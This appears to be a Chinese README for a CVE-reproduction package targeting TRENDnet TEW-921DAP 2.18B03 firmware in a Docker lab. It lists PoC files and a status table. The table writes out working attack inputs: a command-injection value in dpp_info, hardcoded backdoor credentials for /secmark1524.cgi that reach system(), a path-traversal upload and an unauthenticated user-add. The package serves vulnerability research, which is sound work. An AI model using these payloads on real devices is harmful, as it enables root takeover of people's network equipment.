# TRENDnet TEW-921DAP 2.18B03 — CVE-2026-155980 复现交付

## 内容

- `poc/CVE-2026-155980.py` — 针对厂商 uhttpd（`/json` Lua handler）的 PoC：
  无 session token 的对照（`7508`）→ 默认配置下经 auto-login 端点取 token →
  良性 `dpp_info` 对照 → `dpp_info="$(id>/www/<nonce>.html)"` 触发 → 回读 `uid=0(root)`。
- `evidence/CVE-2026-155980.pcap` — 122 帧抓包（`evidence/SHA256SUMS`、`evidence/MAP.tsv`）。
- `REPORT-CVE-2026-155980.md` — 复现报告：前置条件、环境、逐流证据、对照表、与公告差异、边界。
- `MANIFEST.json` — 交付契约（schema=1）。
- 扩展候选（同一固件，来自种子 CVE-2026-155980 的 NVD/CVE.org 关键词检索，见
  `docs/CVE-2026-155980-nvd-candidates.md`）：
  - `CVE-2026-155983` — /www/json/get_func.lua `cloud_user_list_add`（JSON Dispatcher）缺失认证：
    `poc/CVE-2026-155983.py`、`evidence/CVE-2026-155983.pcap`、`REPORT-CVE-2026-155983.md`
  - `CVE-2026-155982` — /www/cgi/ssi ICP 上传 `file_path` 路径穿越/无限制上传：
    `poc/CVE-2026-155982.py`、`evidence/CVE-2026-155982.pcap`、`REPORT-CVE-2026-155982.md`
  - `CVE-2026-155984` — /www/cgi/ssi 缺失认证（/secmark1524.cgi 硬编码 mp_setkey → root `system()`）：
    `poc/CVE-2026-155984.py`、`evidence/CVE-2026-155984.pcap`、`REPORT-CVE-2026-155984.md`

## 镜像

- tag `tew-921dap:2.18b03`（本机构建时同时打了内部命名空间前缀，交付文档不写），
  digest `sha256:ad922c175d1328922b23f65dbf2e1aa7ee1b8e6d88fc9709cd29932b0d7e9c0f`。
- 镜像 rootfs = 官方 `TEW921DAP_FW2.18B03.bin`（md5 `1f21ef781f1aadc9beef2b616301e9d7`）的 UBI/SquashFS 卷
  `ubi_rootfs`；厂商 `uhttpd`（md5 `c015a0a4a630619cf972166b7110b233`）、`uhttpd_lua.so`、`luajit` 和
  `/www/json/ezmesh_connect.lua`（md5 `dd1b291aabc1cb4bd780fb6bbdedf088`）原样运行。
- 启动契约：`docker run -itdP <image>`（80/443 已 EXPOSE，无额外参数；`-e LAB_ONBOARDING=none` 可切到
  出厂 `OnboardingType=''` 做对照）。默认启动用厂商 `uci` 设置公告前提
  `repacd.MAPConfig.OnboardingType='dpp'`。
- 厂商二进制是 aarch64，但 LuaJIT 2.1.0-beta2 在 48-bit VA 内核上会拒绝高地址 lightuserdata，
  镜像内用 `qemu-aarch64-static`（7.2.22）运行厂商 uhttpd，与公告作者的做法一致。

## 复跑

```bash
docker run -itdP --name tew921dap-lab "$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':2.18b03$' | head -1)"
PORT=$(docker port tew921dap-lab 80/tcp | awk -F: '{print $NF}')
bash "$KIT/scripts/repro-verify.sh" poc/CVE-2026-155980.py \
     --target "http://127.0.0.1:$PORT" --cve CVE-2026-155980 \
     --capture-port "$PORT" --iface lo0 --max-secs 60 --update-manifest
docker rm -f tew921dap-lab
```

## 状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-155980 | PASS | 122 | evidence/CVE-2026-155980.pcap | poc/CVE-2026-155980.py | REPORT-CVE-2026-155980.md | verdict 7508 gate without token; with default auto-login token POST /json/ezmesh_connect dpp_info=$(id>/www/RV-9e98f005a039ee79ab52daab.html) -> GET /RV-9e98f005a039ee79ab52daab.html = uid=0(root) gid=0(root) groups=0(root) |
| CVE-2026-155983 | PASS | 87 | evidence/CVE-2026-155983.pcap | poc/CVE-2026-155983.py | REPORT-CVE-2026-155983.md | 7508 without token; with default auto-login token POST /json/data captive_portal.config.cloud_user_list_add user=rvuRV44b7fde5f7c79046d0 -> user_list={"captive_portal.config.user_list": ["rvuRV44b7fde5f7c79046d0;rvpRV44b7fde5f7c79046d0;yes;60"]} |
| CVE-2026-155982 | PASS | 102 | evidence/CVE-2026-155982.pcap | poc/CVE-2026-155982.py | REPORT-CVE-2026-155982.md | 7508 without token; with default auto-login token upload file_path=/../json/ file=rvmodRV0355bf37f8d891ac16efdb.lua -> GET /json/rvmodRV0355bf37f8d891ac16efdb = lua-ok RV-0355bf37f8d891ac16efdbee |
| CVE-2026-155984 | PASS | 46 | evidence/CVE-2026-155984.pcap | poc/CVE-2026-155984.py | REPORT-CVE-2026-155984.md | unauthenticated POST /secmark1524.cgi accu=mp1524 pass=kmark43 code=smpwdc hash=/lJ9NwfO3rRGcAkzv49mmA1 cmds="tftpd 1>/dev/console" -> system() ran (tftpd usage count 0 -> 1); control with wrong accu did not change the console |

总计 4 条：PASS=4 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
